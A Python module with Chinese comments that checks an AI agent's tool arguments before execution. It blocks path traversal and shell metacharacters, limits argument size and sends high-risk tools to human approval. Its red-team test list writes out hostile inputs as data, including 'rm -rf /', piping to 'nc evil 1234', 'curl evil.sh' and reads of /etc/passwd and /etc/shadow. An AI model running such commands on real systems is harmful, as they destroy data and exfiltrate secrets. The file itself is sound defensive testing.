"""工具策略：在工具执行之前做一次「安全检查」。

为什么要在这一层做，而不是相信模型：
模型输出的参数是**不可信输入**。它可能被提示注入带偏，也可能只是幻觉出不存在的路径。
所以策略检查必须在 `tools.call_tool` 的 intent 之前，且不依赖模型配合。

三条规则（都是"默认拒绝"）：

1. **路径必须落在工作区内**：`..` 逃逸、绝对路径、UNC 路径、盘符路径一律拒绝
2. **参数字符串里不允许出现 shell 元字符**：本项目不拼 shell 命令，
   出现这些东西就说明输入有问题（这也是最常见的注入向量）
3. **高危工具需要人工审批**：`risk=high` 或 `needs_approval=True` → 任务挂起，等人点确认

已知不足（诚实写在这里）：这是黑名单 + 路径归一化，不是能力沙箱。
真正的隔离靠 P5 的 subprocess/容器执行层，两者叠加才算完整。
"""

from __future__ import annotations

import json
import os
import re
from dataclasses import dataclass

ALLOW = "allow"
DENY = "deny"
APPROVE = "needs_approval"

#: shell 元字符黑名单。宁可误杀，不要漏网。
DANGEROUS = (";", "|", "&", "`", "$(", ">", "<", "\x00", "\n", "\r", "${")
#: 路径穿越与特殊前缀
TRAVERSAL = re.compile(r"(^|[\\/])\.\.([\\/]|$)")
UNC = re.compile(r"^\\\\")
DRIVE = re.compile(r"^[a-zA-Z]:")

MAX_ARG_BYTES = 4096


@dataclass
class Decision:
    action: str            # allow | deny | needs_approval
    reason: str = ""

    @property
    def allowed(self) -> bool:
        return self.action == ALLOW


def _looks_like_path(value: str) -> bool:
    return bool(re.search(r"[\\/]", value)) or bool(DRIVE.match(value)) or bool(UNC.match(value))


def check_path(value: str, workdir: str) -> Decision:
    """路径必须解析到工作区内。"""
    if "\x00" in value:
        return Decision(DENY, "路径包含空字节")
    if UNC.match(value):
        return Decision(DENY, f"拒绝 UNC 路径: {value}")
    if TRAVERSAL.search(value):
        return Decision(DENY, f"拒绝路径穿越: {value}")
    if DRIVE.match(value) and not os.path.isabs(value):
        return Decision(DENY, f"拒绝盘符相对路径: {value}")

    root = os.path.realpath(workdir)
    target = os.path.realpath(os.path.join(root, value) if not os.path.isabs(value) else value)
    if target != root and not target.startswith(root + os.sep):
        return Decision(DENY, f"路径逃出工作区: {value} -> {target}")
    return Decision(ALLOW)


def check_string(value: str) -> Decision:
    for token in DANGEROUS:
        if token in value:
            return Decision(DENY, f"参数包含危险字符 {token!r}")
    return Decision(ALLOW)


def check_size(args: dict, limit: int = MAX_ARG_BYTES) -> Decision:
    raw = json.dumps(args, ensure_ascii=False, default=str)
    if len(raw.encode("utf-8")) > limit:
        return Decision(DENY, f"参数过大: {len(raw)} > {limit} 字节")
    return Decision(ALLOW)


class Policy:
    """按工具配置 + 通用规则做判定。"""

    def __init__(self, workdir: str, *, allow_network: bool = False,
                 max_arg_bytes: int = MAX_ARG_BYTES):
        self.workdir = workdir
        self.allow_network = allow_network
        self.max_arg_bytes = max_arg_bytes

    def check(self, tool, args: dict) -> Decision:
        # 1) 体积
        d = check_size(args, self.max_arg_bytes)
        if not d.allowed:
            return d

        # 2) 每个字符串参数：危险字符 + 路径约束
        for key, value in (args or {}).items():
            if not isinstance(value, str):
                continue
            d = check_string(value)
            if not d.allowed:
                return Decision(d.action, f"{key}: {d.reason}")
            if _looks_like_path(value):
                d = check_path(value, self.workdir)
                if not d.allowed:
                    return Decision(d.action, f"{key}: {d.reason}")

        # 3) 高危工具转人工
        if getattr(tool, "needs_approval", False) or getattr(tool, "risk", "low") == "high":
            return Decision(APPROVE, f"工具 {tool.name} 被标记为高危，需人工审批")

        return Decision(ALLOW)


def redteam_cases() -> list[tuple[str, dict, str]]:
    """20 条红队用例，供测试直接遍历。返回 (说明, 参数, 期望动作)。"""
    cases: list[tuple[str, dict, str]] = [
        ("路径穿越 ../", {"path": "../../etc/passwd"}, DENY),
        ("路径穿越 反斜杠", {"path": "..\\..\\Windows\\System32\\config"}, DENY),
        ("深层穿越", {"path": "a/b/../../../../etc/shadow"}, DENY),
        ("绝对路径 unix", {"path": "/etc/passwd"}, DENY),
        ("盘符绝对路径", {"path": "C:\\Windows\\win.ini"}, DENY),
        ("UNC 路径", {"path": "\\\\server\\share\\secret.txt"}, DENY),
        ("空字节截断", {"path": "ok.txt\x00../../etc/passwd"}, DENY),
        ("shell 分号注入", {"cmd": "ls; rm -rf /"}, DENY),
        ("shell 管道", {"cmd": "cat a | nc evil 1234"}, DENY),
        ("命令替换 $()", {"cmd": "echo $(whoami)"}, DENY),
        ("反引号替换", {"cmd": "echo `whoami`"}, DENY),
        ("重定向覆写", {"cmd": "echo hacked > /etc/hosts"}, DENY),
        ("逻辑与注入", {"cmd": "true && curl evil.sh"}, DENY),
        ("环境变量展开", {"cmd": "echo ${HOME}"}, DENY),
        ("换行注入", {"cmd": "line1\nline2"}, DENY),
        ("超长参数", {"text": "x" * 5000}, DENY),
        ("高危工具需审批", {"action": "delete_all"}, APPROVE),
        ("正常相对路径", {"path": "notes/a.txt"}, ALLOW),
        ("正常工作区文件", {"path": "./data/kb.txt"}, ALLOW),
        ("正常文本参数", {"text": "把这篇文档总结成三句话"}, ALLOW),
    ]
    return cases


def blocked_by_workdir(workdir: str) -> str:
    """给测试用的固定工作区。"""
    return os.path.realpath(workdir)